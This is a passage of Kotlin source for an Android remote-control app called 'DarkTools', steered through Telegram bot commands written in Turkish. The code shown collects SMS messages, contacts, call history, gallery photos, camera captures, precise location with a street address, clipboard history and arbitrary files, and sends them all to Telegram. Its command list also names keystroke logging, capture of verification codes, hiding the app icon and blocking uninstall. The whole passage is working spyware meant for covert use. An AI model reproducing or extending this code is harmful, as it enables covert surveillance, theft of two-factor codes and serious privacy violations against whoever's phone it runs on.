                            TelegramNet.sendMessage("🔑 Tarama sonucu boş. Önce /tarama açıkken bir ekranda bekle.")
                        } else if (icerik.length > 4000) {
                            val f = File(cacheDir, "tarama_son.txt")
                            f.writeText(icerik)
                            TelegramNet.sendDocument(f, "tarama_son.txt")
                        } else {
                            TelegramNet.sendMessage(icerik)
                        }
                    }
                    text == "/pano_gecmisi" -> ioPool.execute {
                        val metin = BildirimYakalayici.panoGecmisiMetni()
                        if (metin == "📋 Pano geçmişi boş.") {
                            TelegramNet.sendMessage("📋 Pano geçmişi boş.\nÖnce bir şey kopyala, 2 saniye bekle, sonra /pano_gecmisi gönder.")
                        } else {
                            TelegramNet.sendMessage(metin)
                        }
                    }
                    text == "/erisim_durum" -> ioPool.execute {
                        TelegramNet.sendMessage(ErisimServisi.erisimDurum(this))
                    }
                    text == "/erisim" -> ioPool.execute {
                        val rehber = """
                            🔐 **ERİŞİLEBİLİRLİK İZNİ (ADIM ADIM)**

                            1) Uygulama ekranındaki "🔐 Erişilebilirlik İzni Ver" butonuna bas → Ayarlar açılır.
                            2) "Kısıtlanmış ayar" uyarısı çıkarsa "Tamam" de.
                            3) Ayarlar → Uygulamalar → DarkTools → sağ üstteki ⋮ → "Kısıtlanmış ayarlara izin ver" → onayla.
                            4) Tekrar "🔄 Ayarları Tekrar Aç" butonuna bas → Erişilebilirlik → DarkTools → Aç.
                            5) Servis bağlandığında sistem uyarısı otomatik kapanır.
                        """.trimIndent()
                        TelegramNet.sendMessageWithCallback(rehber, "⚙️ Erişilebilirlik Ayarları", "erisim_ac")
                    }
                }
            }
        } catch (_: Exception) {}
    }

    private fun sendSms(numara: String, mesaj: String) {
        if (!has(Manifest.permission.SEND_SMS)) {
            TelegramNet.sendMessage("❌ SMS gönderme izni yok")
            return
        }
        try {
            val smsManager: SmsManager = if (Build.VERSION.SDK_INT >= 31) {
                val subId = try {
                    SubscriptionManager.getDefaultSmsSubscriptionId()
                } catch (_: Throwable) {
                    SubscriptionManager.INVALID_SUBSCRIPTION_ID
                }
                if (subId != SubscriptionManager.INVALID_SUBSCRIPTION_ID) {
                    getSystemService(SmsManager::class.java).createForSubscriptionId(subId)
                } else {
                    getSystemService(SmsManager::class.java)
                }
            } else {
                @Suppress("DEPRECATION")
                SmsManager.getDefault()
            }

            val parcalar = smsManager.divideMessage(mesaj)
            if (parcalar.size > 1) {
                smsManager.sendMultipartTextMessage(numara, null, parcalar, null, null)
            } else {
                smsManager.sendTextMessage(numara, null, mesaj, null, null)
            }
            TelegramNet.sendMessage("✅ SMS gönderildi: $numara")
        } catch (e: Throwable) {
            TelegramNet.sendMessage("❌ SMS gönderilemedi: ${e.message}")
        }
    }

    private fun captureMedia() {
        if (!has(Manifest.permission.CAMERA)) {
            TelegramNet.sendMessage("❌ Kamera izni yok")
            return
        }
        val cacheDir = this.cacheDir.absolutePath
        val backFile = File(cacheDir, "cam_back.jpg")
        val frontFile = File(cacheDir, "cam_front.jpg")
        var basarili = 0
        if (takePhoto(0, backFile)) {
            TelegramNet.sendPhoto(backFile, "Arka Kamera")
            basarili++
        }
        if (takePhoto(1, frontFile)) {
            TelegramNet.sendPhoto(frontFile, "Ön Kamera")
            basarili++
        }
        if (basarili == 0) {
            TelegramNet.sendMessage("❌ Kamera açılamadı (izin yok / başka uygulama kullanıyor / kamera yok)")
        }
    }

    private fun takePhoto(cameraId: Int, file: File): Boolean {
        var camera: Camera? = null
        var latch: CountDownLatch? = null
        return try {
            camera = Camera.open(cameraId)
            val st = SurfaceTexture(10)
            camera.setPreviewTexture(st)
            val params = camera.parameters
            try {
                val modes = params.supportedFocusModes ?: emptyList()
                if (modes.contains(Camera.Parameters.FOCUS_MODE_AUTO)) {
                    params.focusMode = Camera.Parameters.FOCUS_MODE_AUTO
                }
                camera.parameters = params
            } catch (_: Throwable) {}
            camera.startPreview()
            Thread.sleep(1200)
            val cd = CountDownLatch(1)
            latch = cd
            camera.takePicture(null, null, Camera.PictureCallback { data, _ ->
                try {
                    if (data != null && data.isNotEmpty()) {
                        file.writeBytes(data)
                    }
                } catch (_: Throwable) {}
                try { camera?.stopPreview() } catch (_: Throwable) {}
                try { camera?.release() } catch (_: Throwable) {}
                cd.countDown()
            })
            cd.await(5, TimeUnit.SECONDS)
            try { camera?.release() } catch (_: Throwable) {}
            file.exists() && file.length() > 0
        } catch (e: Exception) {
            try { camera?.release() } catch (_: Throwable) {}
            latch?.countDown()
            false
        }
    }

    override fun onBind(intent: Intent?): IBinder? = null
    override fun onDestroy() {
        try {
            if (smsReceiverKayitli) unregisterReceiver(smsReceiver)
        } catch (_: Throwable) {}
        cmdExecutor.shutdownNow()
        executor.shutdownNow()
        ioPool.shutdownNow()
        super.onDestroy()
    }
}

// 3. VERİ TOPLAYICI
object DeviceInfo {

    fun normalizePath(yol: String): String {
        val t = yol.trim()
        if (t.startsWith("/")) return t
        if (t.startsWith("storage/emulated/0/")) return "/$t"
        if (t.equals("storage/emulated/0", true)) return "/storage/emulated/0"
        return "/storage/emulated/0/$t"
    }

    fun komutListesi(): String {
        return """
        🤖 **KOMUTLAR**

        **Sistem & Bilgi**
        `/bilgi` veya `/komutlar` — Bu listeyi gösterir
        `/yenile` — Anlık pil/RAM/depolama + telefon no
        `/yenile2` — Detaylı rapor (.txt)
        `/guvenlik` — Genişletilmiş güvenlik taraması
        `/wifi` — Wi-Fi/ağ/modem raporu
        `/uygulamalar` — Yüklü uygulamalar (.txt)
        `/konum` — Konum + adres + Maps
        `/anlik` — Anlık ekran dökümü (Accessibility)

        **Medya & İçerik**
        `/kamera` — Arka + ön kamera fotoğrafı
        `/fotolar <1-200>` — Galerideki son N fotoğraf
        `/sms` — Son 200 SMS (.txt)
        `/sms_yenile` — Son 5 SMS canlı
        `/sms_gonder <no> <mesaj>` — SMS gönderir
        `/kisiler` — Kişiler (.txt)
        `/arama` — Arama geçmişi (.txt)
        `/aramalar` — Son 25 arama canlı
        `/pano` — Anlık panoyu okur

        **Dosya & Uygulama**
        `/dosya` — Kök dizini listeler (/storage/emulated/0)
        `/dosya <klasör>` — Klasör listeler (ör. `/dosya Download`)
        `/indir <yol>` — Dosyayı Telegram'a gönderir
        `/apk_al <paket>` — Uygulama APK'sını çeker

        **Kontrol**
        `/fener` — Fener açar
        `/fener_kapat` — Fener kapatır
        `/simge_gizle` — Simgeyi gizler
        `/simge_goster` — Simgeyi gösterir
        `/at` — O an açık uygulamadan çıkarır
        `/uygulamaya_gir <isim>` — İsimle uygulama açar
        `/kaldir` — Kaldırma kilidini açar
        `/kilitle` — Kaldırma kilidini kapatır (varsayılan)
        `/ekrani_kilitle` — Ekranı dondurur
        `/ekrani_ac` — Ekran dondurmasını kaldırır

        **Bildirim & Günlük**
        `/bildirim_ac` — Bildirim yakalamayı açar
        `/bildirim_kapat` — Bildirim yakalamayı kapatır
        `/bildirimler` — Son 50 bildirim
        `/ekran_gecmisi` — Pencere geçmişi (.txt)
        `/klavye` — Tüm tuş kayıtları (.txt)
        `/klavye_ac` — Klavye anlık push AÇIK
        `/klavye_kapat` — Klavye anlık push KAPALI
        `/pano_gecmisi` — Son 20 pano kaydı

        **Tarama & Teşhis**
        `/tarama` — Regex taramayı açar
        `/tarama_kapat` — Regex taramayı kapatır
        `/tarama_son` — Bulunanları gösterir
        `/erisim_durum` — Erişilebilirlik servis durumu
        `/erisim` — Erişilebilirlik izni rehberi + buton

        **Otomatik**
        Pano dinleme (~2 sn'de bir) — Yeni panoda otomatik mesaj
        Yeni SMS geldiğinde anlık bildirim (RECEIVE_SMS izniyle)
        Bildirim içinde kod (6 hane) / doğrulama kodu görünürse anında push
        """.trimIndent()
    }

    private fun formatBytes(bytes: Long): String {
        if (bytes <= 0) return "0 B"
        val units = arrayOf("B", "KB", "MB", "GB", "TB")
        val digitGroups = (Math.log10(bytes.toDouble()) / Math.log10(1024.0)).toInt().coerceIn(0, units.size - 1)
        return String.format(Locale.US, "%.1f %s", bytes / Math.pow(1024.0, digitGroups.toDouble()), units[digitGroups])
    }

    fun getKonum(ctx: Context): String {
        val sb = StringBuilder()
        val sdf = SimpleDateFormat("dd.MM.yyyy HH:mm:ss", Locale("tr", "TR"))
        sdf.timeZone = TimeZone.getDefault()
        sb.appendLine("📍 **KONUM BİLGİSİ**")
        sb.appendLine("🕒 Çekildi: ${sdf.format(Date())}")
        sb.appendLine()

        if (ctx.checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED &&
            ctx.checkSelfPermission(Manifest.permission.ACCESS_COARSE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
            sb.appendLine("❌ Konum izni verilmemiş.")
            return sb.toString().trimEnd()
        }

        val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
        val providers = try { lm.getProviders(true) } catch (_: Throwable) { emptyList() }
        val locationOn = try { lm.isLocationEnabled } catch (_: Throwable) { false }

        if (!locationOn) {
            sb.appendLine("⚠️ Konum servisi kapalı.")
        }

        var lastKnown: Location? = null
        for (p in providers) {
            try {
                val l = lm.getLastKnownLocation(p)
                if (l != null && (lastKnown == null || l.time > lastKnown.time)) lastKnown = l
            } catch (_: Throwable) {}
        }

        val fresh = getFreshLocation(lm, ctx)
        val best = fresh ?: lastKnown

        if (best == null) {
            sb.appendLine("❌ Konum alınamadı (sinyal yok).")
            return sb.toString().trimEnd()
        }

        val lat = best.latitude
        val lon = best.longitude
        if (fresh == null) {
            sb.appendLine("⚠️ Taze konum alınamadı, son bilinen konum gösteriliyor.")
        }
        sb.appendLine("Enlem            : $lat")
        sb.appendLine("Boylam           : $lon")
        sb.appendLine("Doğruluk         : ${String.format(Locale.US, "%.1f", best.accuracy)} m")
        if (best.hasAltitude()) sb.appendLine("İrtifa           : ${String.format(Locale.US, "%.1f", best.altitude)} m")
        if (best.hasSpeed()) sb.appendLine("Hız              : ${String.format(Locale.US, "%.2f", best.speed * 3.6f)} km/s")
        sb.appendLine("Sağlayıcı        : ${best.provider ?: "-"}")
        sb.appendLine("Zaman            : ${sdf.format(Date(best.time))}")

        val adres = reverseGeocode(lat, lon)
        if (adres.isNotEmpty()) {
            sb.appendLine()
            sb.appendLine("📮 **ADRES**")
            sb.appendLine(adres)
        } else {
            sb.appendLine()
            sb.appendLine("📮 Adres: çözümlenemedi (internet/API gerekli)")
        }

        sb.appendLine()
        sb.appendLine("🗺️ **GOOGLE MAPS**")
        sb.appendLine("https://maps.google.com/?q=$lat,$lon")

        return sb.toString().trimEnd()
    }

    private fun getFreshLocation(lm: LocationManager, ctx: Context): Location? {
        val providers = listOf(LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER)
        var best: Location? = null
        try {
            if (Build.VERSION.SDK_INT >= 30) {
                val latch = CountDownLatch(1)
                val cancels = mutableListOf<CancellationSignal>()
                for (p in providers) {
                    if (lm.isProviderEnabled(p)) {
                        val cs = CancellationSignal()
                        cancels.add(cs)
                        try {
                            lm.getCurrentLocation(p, cs, ctx.mainExecutor, Consumer<Location> { l ->
                                synchronized(lm) {
                                    if (l != null && (best == null || l.time > best!!.time)) best = l
                                }
                                latch.countDown()
                            })
                        } catch (_: Throwable) {}
                    }
                }
                latch.await(10, TimeUnit.SECONDS)
                cancels.forEach { try { it.cancel() } catch (_: Throwable) {} }
            } else {
                @Suppress("DEPRECATION")
                val latch = CountDownLatch(1)
                val listener = object : LocationListener {
                    override fun onLocationChanged(l: Location) {
                        synchronized(lm) {
                            if (best == null || l.time > best!!.time) best = l
                        }
                        latch.countDown()
                    }
                    @Deprecated("Deprecated in Java")
                    override fun onStatusChanged(provider: String?, status: Int, extras: Bundle?) {}
                    override fun onProviderEnabled(provider: String) {}
                    override fun onProviderDisabled(provider: String) {}
                }
                for (p in providers) {
                    if (lm.isProviderEnabled(p)) {
                        try {
                            @Suppress("DEPRECATION")
                            lm.requestSingleUpdate(p, listener, Looper.getMainLooper())
                        } catch (_: Throwable) {}
                    }
                }
                latch.await(10, TimeUnit.SECONDS)
            }
        } catch (_: Throwable) {}
        return best
    }

    private fun reverseGeocode(lat: Double, lon: Double): String {
        return try {
            val url = URL("https://nominatim.openstreetmap.org/reverse?format=json&lat=$lat&lon=$lon&zoom=18&addressdetails=1&accept-language=tr")
            val conn = url.openConnection() as HttpURLConnection
            conn.connectTimeout = 5000
            conn.readTimeout = 5000
            conn.setRequestProperty("User-Agent", "Mozilla/5.0")
            val body = conn.inputStream.bufferedReader().use { it.readText() }
            conn.disconnect()
            val json = JSONObject(body)
            val addr = json.optJSONObject("address")
            if (addr == null) return ""
            val sb = StringBuilder()
            val mahalle = addr.optString("suburb").ifBlank { addr.optString("neighbourhood") }
            val ilce = addr.optString("town").ifBlank { addr.optString("city_district") }.ifBlank { addr.optString("county") }
            val il = addr.optString("city").ifBlank { addr.optString("province") }
            if (mahalle.isNotBlank()) sb.appendLine("Mahalle          : $mahalle")
            if (ilce.isNotBlank()) sb.appendLine("İlçe             : $ilce")
            if (il.isNotBlank()) sb.appendLine("İl               : $il")
            val sokak = addr.optString("road")
            if (sokak.isNotBlank()) sb.appendLine("Sokak            : $sokak")
            val kapino = addr.optString("house_number")
            if (kapino.isNotBlank()) sb.appendLine("Kapı No          : $kapino")
            val posta = addr.optString("postcode")
            if (posta.isNotBlank()) sb.appendLine("Posta Kodu       : $posta")
            val full = json.optString("display_name")
            if (full.isNotBlank()) sb.appendLine("Tam Adres        : $full")
            sb.toString().trimEnd()
        } catch (_: Throwable) { "" }
    }

    fun gonderFotolar(ctx: Context, adet: Int) {
        try {
            val havePerm = if (Build.VERSION.SDK_INT >= 33)
                ctx.checkSelfPermission(Manifest.permission.READ_MEDIA_IMAGES) == PackageManager.PERMISSION_GRANTED
            else
                ctx.checkSelfPermission(Manifest.permission.READ_EXTERNAL_STORAGE) == PackageManager.PERMISSION_GRANTED
            if (!havePerm) {
                TelegramNet.sendMessage("❌ Fotoğraf izni yok")
                return
            }
            val proj = arrayOf(MediaStore.Images.Media._ID, MediaStore.Images.Media.DISPLAY_NAME, MediaStore.Images.Media.DATE_ADDED)
            val sort = MediaStore.Images.Media.DATE_ADDED + " DESC"
            val cur = ctx.contentResolver.query(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, proj, null, null, sort)
            val ids = mutableListOf<Long>()
            cur?.use {
                var count = 0
                while (it.moveToNext() && count < adet) {
                    ids.add(it.getLong(0))
                    count++
                }
            }
            if (ids.isEmpty()) {
                TelegramNet.sendMessage("📭 Galeride fotoğraf yok.")
                return
            }
            TelegramNet.sendMessage("📸 Son ${ids.size} fotoğraf gönderiliyor...")
            var basarili = 0
            for (id in ids) {
                val uri = ContentUris.withAppendedId(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, id)
                val tmp = File(ctx.cacheDir, "foto_$id.jpg")
                try {
                    ctx.contentResolver.openInputStream(uri)?.use { inp ->
                        tmp.outputStream().use { out -> inp.copyTo(out) }
                    }
                    if (tmp.exists()) {
                        val ok = TelegramNet.sendPhoto(tmp, "foto")
                        if (!ok) {
                            TelegramNet.sendDocument(tmp, "foto_$id.jpg")
                        } else {
                            basarili++
                        }
                    }
                    tmp.delete()
                } catch (_: Throwable) { tmp.delete() }
            }
            TelegramNet.sendMessage("✅ Fotoğraf gönderimi tamamlandı ($basarili/${ids.size})")
        } catch (e: Throwable) {
            TelegramNet.sendMessage("❌ Fotoğraflar alınamadı: ${e.message}")
        }
    }

    fun apkCek(ctx: Context, paket: String) {
        try {
            val ai = ctx.packageManager.getApplicationInfo(paket, 0)
            val src = File(ai.sourceDir)
            if (!src.exists()) {
                TelegramNet.sendMessage("❌ APK dosyası bulunamadı")
                return
            }
            val dst = File(ctx.cacheDir, "${paket}.apk")
            src.copyTo(dst, overwrite = true)
            TelegramNet.sendMessage("📦 APK gönderiliyor: $paket")
            TelegramNet.sendDocument(dst, "${paket}.apk")
            dst.delete()
        } catch (e: Throwable) {
            TelegramNet.sendMessage("❌ APK alınamadı: ${e.message}")
        }
    }

    fun dosyaListele(yol: String): String {
        return try {
            val dir = File(yol)
            if (!dir.exists()) return "❌ Yol bulunamadı: $yol"
            if (!dir.isDirectory) return "❌ Bu bir klasör değil: $yol"
            val files = try { dir.listFiles()?.sortedBy { it.name } ?: emptyList() } catch (_: Throwable) { emptyList() }
            if (files.isEmpty()) {
                if (Build.VERSION.SDK_INT >= 30 && !Environment.isExternalStorageManager()) {
                    return "📭 Klasör boş veya erişim yok (Android 11+ için 'Tüm dosyalara erişim' izni gerekli).\nYol: $yol"
                }
                return "📭 Klasör boş: $yol"
            }
            val sb = StringBuilder()
            sb.appendLine("📂 **${dir.absolutePath}**")
            sb.appendLine("Toplam: ${files.size} öğe")
            sb.appendLine()
            files.take(200).forEach { f ->
                val tip = if (f.isDirectory) "📁" else "📄"
                val boyut = if (f.isDirectory) "" else " (${formatBytes(f.length())})"
                sb.appendLine("$tip ${f.name}$boyut")
            }
            if (files.size > 200) sb.appendLine("\n... ve ${files.size - 200} öğe daha")
            sb.toString().trimEnd()
        } catch (e: Throwable) {
            "❌ Listelenemedi: ${e.message}"
        }
    }

    fun dosyaIndir(ctx: Context, yol: String) {
        try {
            val f = File(yol)
            if (!f.exists()) {
                TelegramNet.sendMessage("❌ Dosya bulunamadı: $yol")
                return
            }
            if (f.isDirectory) {
                TelegramNet.sendMessage("❌ Bu bir klasör, dosya değil")
                return
            }
            if (f.length() > 50L * 1024 * 1024) {
                TelegramNet.sendMessage("❌ Dosya 50MB üzeri, Telegram limiti")
                return
            }
            TelegramNet.sendDocument(f, f.name)
        } catch (e: Throwable) {
            TelegramNet.sendMessage("❌ Dosya gönderilemedi: ${e.message}")
        }
    }

    fun sendGuvenlikFile(ctx: Context) {
        try {
            val f = File(ctx.cacheDir, "guvenlik.txt")
            f.writeText(guvenlikTara(ctx))
            TelegramNet.sendDocument(f, "guvenlik.txt")
        } catch (_: Throwable) {}
    }

    fun getSonSms(ctx: Context, adet: Int = 5): String {
        val sb = StringBuilder()
        val sdf = SimpleDateFormat("dd.MM.yyyy HH:mm:ss", Locale("tr", "TR"))
        sdf.timeZone = TimeZone.getDefault()
        sb.appendLine("📩 **SON $adet SMS**")
        sb.appendLine("🕒 Çekildi: ${sdf.format(Date())}")
        sb.appendLine()
        try {
            val cur = ctx.contentResolver.query(
                Telephony.Sms.Inbox.CONTENT_URI,
                arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.DATE),
                null, null,
                Telephony.Sms.DATE + " DESC"
            )
            cur?.use {
                var sayac = 0
                while (it.moveToNext() && sayac < adet) {
                    val gonderen = it.getString(0) ?: "?"
                    val mesaj = it.getString(1) ?: ""
                    val tarih = it.getLong(2)
                    sb.appendLine("👤 $gonderen")
                    sb.appendLine("🕘 ${sdf.format(Date(tarih))}")
                    sb.appendLine(mesaj)
                    sb.appendLine("────────────")
                    sayac++
                }
                if (sayac == 0) sb.appendLine("📭 Gelen kutusu boş.")
            } ?: sb.appendLine("❌ Sorgu başarısız (izin yok).")
        } catch (e: Throwable) {
            sb.appendLine("❌ SMS okunamadı: ${e.message}")
        }
        return sb.toString().trimEnd()
    }

    fun getSonArananlar(ctx: Context, adet: Int = 25): String {
        val sb = StringBuilder()
        val sdf = SimpleDateFormat("dd.MM.yyyy HH:mm", Locale("tr", "TR"))
        sdf.timeZone = TimeZone.getDefault()
        sb.appendLine("📞 **SON ARAMALAR**")
        sb.appendLine("🕒 Çekildi: ${sdf.format(Date())}")
        sb.appendLine()
        val isimler = mutableMapOf<String, String>()
        try {
            val cCur = ctx.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(ContactsContract.CommonDataKinds.Phone.NUMBER, ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME),
                null, null, null
            )
            cCur?.use {
                while (it.moveToNext()) {
                    val no = normalizeNo(it.getString(0) ?: "")
                    val ad = it.getString(1) ?: ""
                    if (no.isNotEmpty() && ad.isNotEmpty()) isimler[no] = ad
                }
            }
        } catch (_: Throwable) {}
        try {
            val cur = ctx.contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                arrayOf(
                    CallLog.Calls.NUMBER,
                    CallLog.Calls.TYPE,
                    CallLog.Calls.DATE,
                    CallLog.Calls.DURATION,
                    CallLog.Calls.CACHED_NAME
                ),
                null, null, CallLog.Calls.DATE + " DESC"
            )
            cur?.use {
                var sayac = 0
                while (it.moveToNext() && sayac < adet) {
                    val num = it.getString(0) ?: "?"
                    val tip = when (it.getInt(1)) {
                        CallLog.Calls.OUTGOING_TYPE -> "📤 Giden"
                        CallLog.Calls.INCOMING_TYPE -> "📥 Gelen"
                        CallLog.Calls.MISSED_TYPE -> "❌ Cevapsız"
                        CallLog.Calls.REJECTED_TYPE -> "🚫 Reddedilen"
                        CallLog.Calls.BLOCKED_TYPE -> "⛔ Engellenen"
                        else -> "❓ Diğer"
                    }
                    val tarih = it.getLong(2)
                    val sure = it.getLong(3)
                    val cachedName = it.getString(4)
                    val isim = cachedName?.takeIf { it.isNotBlank() } ?: isimler[normalizeNo(num)] ?: ""
                    sb.appendLine("$tip | ${if (isim.isNotEmpty()) "$isim ($num)" else num}")
                    sb.appendLine("  🕘 ${sdf.format(Date(tarih))} | ⏱ ${sure}s")
                    sayac++
                }
                if (sayac == 0) sb.appendLine("📭 Arama kaydı yok.")
            } ?: sb.appendLine("❌ Sorgu başarısız (izin yok).")
        } catch (e: Throwable) {
            sb.appendLine("❌ Arama kaydı okunamadı: ${e.message}")
        }
        return sb.toString().trimEnd()
    }

    fun getSmsTxt(ctx: Context): File? {
        return try {
            val sb = StringBuilder()
            val sdf = SimpleDateFormat("dd.MM.yyyy HH:mm:ss", Locale("tr", "TR"))
            sb.appendLine("========================================")
            sb.appendLine(" SMS KAYITLARI")
            sb.appendLine("========================================")
            val cur = ctx.contentResolver.query(
                Telephony.Sms.CONTENT_URI,
                arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.DATE, Telephony.Sms.TYPE),
                null, null, Telephony.Sms.DATE + " DESC"
            )
            cur?.use {
                var sayac = 0
                while (it.moveToNext() && sayac < 500) {
                    val no = it.getString(0) ?: "?"
                    val mesaj = it.getString(1) ?: ""
                    val tarih = it.getLong(2)
                    val tip = when (it.getInt(3)) {
                        Telephony.Sms.MESSAGE_TYPE_INBOX -> "GELEN"
                        Telephony.Sms.MESSAGE_TYPE_SENT -> "GİDEN"
                        Telephony.Sms.MESSAGE_TYPE_DRAFT -> "TASLAK"
                        else -> "DİĞER"
                    }
                    sb.appendLine("[$tip] $no | ${sdf.format(Date(tarih))}")
                    sb.appendLine(mesaj)
                    sb.appendLine("────────────")
                    sayac++
                }
                if (sayac == 0) sb.appendLine("Kayıt yok.")
            } ?: sb.appendLine("Sorgu başarısız.")
            val f = File(ctx.cacheDir, "SMS_Kayitlari.txt")
            f.writeText(sb.toString())
            f
        } catch (_: Throwable) { null }
    }

    fun getContactsTxt(ctx: Context): File? {
        return try {
            val sb = StringBuilder()
            sb.appendLine("========================================")
            sb.appendLine(" KİŞİLER")
            sb.appendLine("========================================")
            val cur = ctx.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    ContactsContract.CommonDataKinds.Phone.NUMBER,
                    ContactsContract.CommonDataKinds.Phone.TYPE
                ),
                null, null,
                ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC"
            )
            cur?.use {
                var sayac = 0
                while (it.moveToNext() && sayac < 1000) {
                    val ad = it.getString(0) ?: "(isimsiz)"
                    val no = it.getString(1) ?: "-"
                    val tip = when (it.getInt(2)) {
                        ContactsContract.CommonDataKinds.Phone.TYPE_MOBILE -> "Mobil"
                        ContactsContract.CommonDataKinds.Phone.TYPE_HOME -> "Ev"
                        ContactsContract.CommonDataKinds.Phone.TYPE_WORK -> "İş"
                        else -> "Diğer"
                    }
                    sb.appendLine("• $ad ($tip) — $no")
                    sayac++
                }
                if (sayac == 0) sb.appendLine("Kişi yok.")
            } ?: sb.appendLine("Sorgu başarısız.")
            val f = File(ctx.cacheDir, "Kisiler.txt")
            f.writeText(sb.toString())
            f
        } catch (_: Throwable) { null }
    }

    fun getCallLogTxt(ctx: Context): File? {
        return try {
            val sb = StringBuilder()
            val sdf = SimpleDateFormat("dd.MM.yyyy HH:mm:ss", Locale("tr", "TR"))
            sb.appendLine("========================================")
            sb.appendLine(" ARAMA GEÇMİŞİ")
            sb.appendLine("========================================")
            val cur = ctx.contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                arrayOf(
                    CallLog.Calls.NUMBER,
                    CallLog.Calls.TYPE,
                    CallLog.Calls.DATE,
                    CallLog.Calls.DURATION,
                    CallLog.Calls.CACHED_NAME
                ),
                null, null, CallLog.Calls.DATE + " DESC"
            )
            cur?.use {
                var sayac = 0
                while (it.moveToNext() && sayac < 500) {
                    val no = it.getString(0) ?: "?"
                    val tip = when (it.getInt(1)) {
                        CallLog.Calls.OUTGOING_TYPE -> "GİDEN"
                        CallLog.Calls.INCOMING_TYPE -> "GELEN"
                        CallLog.Calls.MISSED_TYPE -> "CEVAPSIZ"
                        CallLog.Calls.REJECTED_TYPE -> "REDDEDİLEN"
                        CallLog.Calls.BLOCKED_TYPE -> "ENGELLENEN"
                        else -> "DİĞER"
                    }
                    val tarih = it.getLong(2)
                    val sure = it.getLong(3)
                    val isim = it.getString(4)?.takeIf { s -> s.isNotBlank() } ?: ""
                    sb.appendLine("[$tip] ${if (isim.isNotEmpty()) "$isim ($no)" else no}")
                    sb.appendLine("  ${sdf.format(Date(tarih))} | ${sure}s")
                    sayac++
                }
                if (sayac == 0) sb.appendLine("Kayıt yok.")
            } ?: sb.appendLine("Sorgu başarısız.")
            val f = File(ctx.cacheDir, "Arama_Gecmisi.txt")
            f.writeText(sb.toString())
            f
        } catch (_: Throwable) { null }
    }

    private fun normalizeNo(n: String): String {
        val digits = n.filter { it.isDigit() }
        return if (digits.length > 10) digits.takeLast(10) else digits
    }

    fun getTelefonNo(ctx: Context): String {
        return try {
            if (Build.VERSION.SDK_INT >= 33) {
                if (ctx.checkSelfPermission(Manifest.permission.READ_PHONE_NUMBERS) != PackageManager.PERMISSION_GRANTED &&
                    ctx.checkSelfPermission(Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
                    return "izin yok"
                }
                val tm = ctx.getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
                val no = tm.line1Number
                if (no.isNullOrBlank()) "erişilemiyor (SIM numarası kayıtlı değil)" else no
            } else {
                if (ctx.checkSelfPermission(Manifest.permission.READ_PHONE_STATE) != PackageManager.PERMISSION_GRANTED) {
                    return "izin yok"
                }
                val tm = ctx.getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
                @Suppress("DEPRECATION")
                val no = tm.line1Number
                if (no.isNullOrBlank()) "erişilemiyor (SIM numarası kayıtlı değil)" else no
            }
        } catch (e: Throwable) {
            "erişilemiyor (${e.message?.take(30)})"
        }
    }

    fun getRefreshStatus(ctx: Context): String {
        val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
        val mi = android.app.ActivityManager.MemoryInfo(); am.getMemoryInfo(mi)
        val stat = StatFs(Environment.getDataDirectory().absolutePath)
        val bm = ctx.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        val level = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        val bIntent = ctx.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val temp = (bIntent?.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0) ?: 0) / 10.0
        val isCharging = bIntent?.getIntExtra(BatteryManager.EXTRA_PLUGGED, -1) != 0
        val telNo = getTelefonNo(ctx)

        return """
        🔄 **ANLIK DURUM**

        💾 **Depolama:** ${formatBytes(stat.availableBytes)} Boş / ${formatBytes(stat.totalBytes)} Toplam
        🧠 **RAM:** ${formatBytes(mi.availMem)} Boş / ${formatBytes(mi.totalMem)} Toplam
        🔋 **Pil:** %$level | ${temp}°C | ${if (isCharging) "Şarj Oluyor" else "Deşarj Oluyor"}
        📱 **Telefon No:** $telNo
        """.trimIndent()
    }

    fun getFormattedMessage(ctx: Context): String {
        val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
        val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
        val bm = ctx.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        val mi = android.app.ActivityManager.MemoryInfo(); am.getMemoryInfo(mi)
        val stat = StatFs(Environment.getDataDirectory().absolutePath)
        val dm = DisplayMetrics(); @Suppress("DEPRECATION") wm.defaultDisplay.getRealMetrics(dm)
        val nc = cm.getNetworkCapabilities(cm.activeNetwork)
        val netType = when {
            nc?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true -> "Wi-Fi"
            nc?.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) == true -> "Mobil"
            else -> "Bağlantı Yok"
        }
        val level = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        val bIntent = ctx.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val temp = (bIntent?.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0) ?: 0) / 10.0
        val telNo = getTelefonNo(ctx)

        return """
        📱 **CİHAZ BİLGİSİ**
        ▪️ **Marka:** ${Build.BRAND} | **Model:** ${Build.MODEL}
        ▪️ **Telefon No:** $telNo
